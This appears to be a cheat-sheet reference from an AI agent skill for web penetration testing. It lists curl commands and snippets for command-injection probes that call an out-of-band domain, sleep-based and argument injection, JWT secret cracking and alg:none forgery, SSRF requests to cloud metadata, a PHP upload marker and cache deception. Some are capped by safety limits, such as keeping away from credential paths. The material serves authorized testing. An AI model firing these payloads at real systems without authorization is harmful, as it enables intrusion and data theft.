# CHEAT SHEETS — COMMAND BINDINGS (references/cheat-sheets.md)

Exact syntax for the bindings referenced across this skill. Placeholders: `$T` = target URL,
`$JAR` = cookie jar file, `$OOB` = your OOB domain, `$TOK` = unique marker token.
All commands run from the session workspace; save outputs into evidence folders.

---

## 1. HTTP CAPTURE (verbatim evidence)

```bash
# Full capture: headers + body to files, timing to stdout
curl -s -D evidence/E01/response-headers.txt "$T" -o evidence/E01/response-body.txt \
     -w 'time_total=%{time_total}\n'

# POST JSON with jar
curl -s -b "$JAR" -c "$JAR" -H 'Content-Type: application/json' \
     -d '{"param":"value"}' "$T/api/endpoint"

# Two-run reproduction (independence rule)
for i in 1 2; do curl -s -D - "$T/probe?run=$i" >> evidence/E01/response.txt; echo; done
```

## 2. DIFFERENTIAL & CHECKS

```bash
diff -u evidence/E01/control.txt evidence/E01/probe.txt > evidence/E01/diff.txt
# Deterministic check (example: marker token present in probe, absent in control)
python3 - <<'EOF' > evidence/E01/check.txt
c=open('evidence/E01/control.txt').read(); p=open('evidence/E01/probe.txt').read()
t='UNIQUE-TOKEN-123'
print('PASS' if (t in p and t not in c) else 'FAIL', '| token in probe:', t in p, '| in control:', t in c)
EOF
```

## 3. WHOAMI GATE (multi-account, before any authz test)

```bash
for A in A B; do curl -s -b "cookies-$A.txt" "$T/api/me" \
     -o "evidence/E00-whoami-$A/response.json"; done
# Record masked identity (first/last 4 chars) in state.md accounts:
```

## 4. JWT TOOLING (all local; zero target traffic except final replay)

```bash
python3 - <<'EOF'
import json,base64
h,p,_=open('jwt.txt').read().strip().split('.')
d=lambda s:json.loads(base64.urlsafe_b64decode(s+'='*(-len(s)%4)))
print(json.dumps(d(h)),json.dumps(d(p)))           # inspect header+payload
EOF

hashcat -a 0 -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt   # HS256 secret brute (LOCAL)

# alg:none replay payload: header {"alg":"none"}, signature empty, trailing dot kept
# Forge/confusion/key-injection: use a saved python script in ./scripts (sign with YOUR key)
```

## 5. FINGERPRINTING

```bash
curl -s -D - -o /dev/null "$T"                                   # header set + order
curl -s -o /dev/null -w '%{http_code}\n' -X XGET "$T"            # malformed method probe
printf 'GET / HTTP/4.4\r\nHost: %s\r\n\r\n' "$H" | timeout 5 openssl s_client -quiet -connect "$H:443" 2>/dev/null
curl -s "$T/package.json" | head -c 400                          # default files (bounded)
# Cookies: read Set-Cookie names (PHPSESSID/JSESSIONID/ASP.NET_SessionId/CFTOKEN)
# JS mining: LinkFinder/GAP on listed script assets -> endpoint map into state.md
```

## 6. OOB / COMMAND-INJECTION MARKERS

```bash
# Channel 2 (OOB), unique label per probe; DNS-label proof only (whoami/uname class)
curl "$T/?q=%26+nslookup+%24(TOKEN).%24OOB+%26"                  # URL-encoded injection
# Channel 3 (time-based, N>=5, median in python — validation-loop §4)
for i in 1 2 3 4 5; do curl -s -o /dev/null -w '%{time_total}\n' "$T/?q=%26+sleep+7+%26"; done
# CWE-88 argument injection shape: ?opt=-exec+id+%3B  (differential: output/behavior change)
# Second-order email: register attacker+$(whoami|{xxd,-p})@your-domain.example (YOUR inbox)
```

## 7. CACHE VERIFICATION

```bash
# Cache-buster per request; verify miss->hit twice via X-Cache / age / timing
for i in 1 2; do curl -s -D - -o /dev/null "$T/user/123/profile/wcd.css?cb=$RANDOM"; done
```

## 8. SSRF SAFE-PROOF (stop-before-credentials)

```bash
# Non-credential metadata paths ONLY:
curl -s "$FETCH_PRIMITIVE?url=http://169.254.169.254/latest/meta-data/ami-id"
curl -s "$FETCH_PRIMITIVE?url=http://metadata.google.internal/computeMetadata/v1/project/project-id" \
     -H 'Metadata-Flavor: Google'    # (header needed only if the PRIMITIVE can send headers)
# NEVER request: /iam/security-credentials/, /computeMetadata/v1/instance/service-accounts/
```

## 9. UPLOAD MARKER

```bash
# Marker payload (echo only — Core §7):  <?php echo 'UNIQUE-TOKEN-123'; ?>
curl -s -b "$JAR" -F "file=@marker.php;type=image/png" "$T/upload"   # Content-Type trick class
# Verify execution: GET the served path; PASS = marker token in body. Clean up after.
```

## 10. URL NORMALIZATION & DEDUP (enumeration hygiene)

```python
# Before comparing enumerations: lowercase host, drop default ports, sort query params,
# strip cache-busters/fragments, collapse double slashes — dedup before spending requests.
```

## 11. GLOSSARY — mapping odd operator terms to bug classes

| Operator says | Test |
|---|---|
| "phl shell" / "PHP shell" | File upload -> web shell matrix (shell-rce §2) + PHP2Shell fingerprint rule (§5) |
| "chain" / "full chain" | chaining.md — build Chain Map, work backwards from impact |
| "stack", "framework" | tech-stack.md pipeline |
| "AI part", "bot", "copilot" | ai-surface.md |
| "they said it's fine" (operator belief) | Core §5.2 — hypothesis, evidence, verdict |
| Unknown term | Do not guess silently: state candidate interpretations, ask, record in state.md |
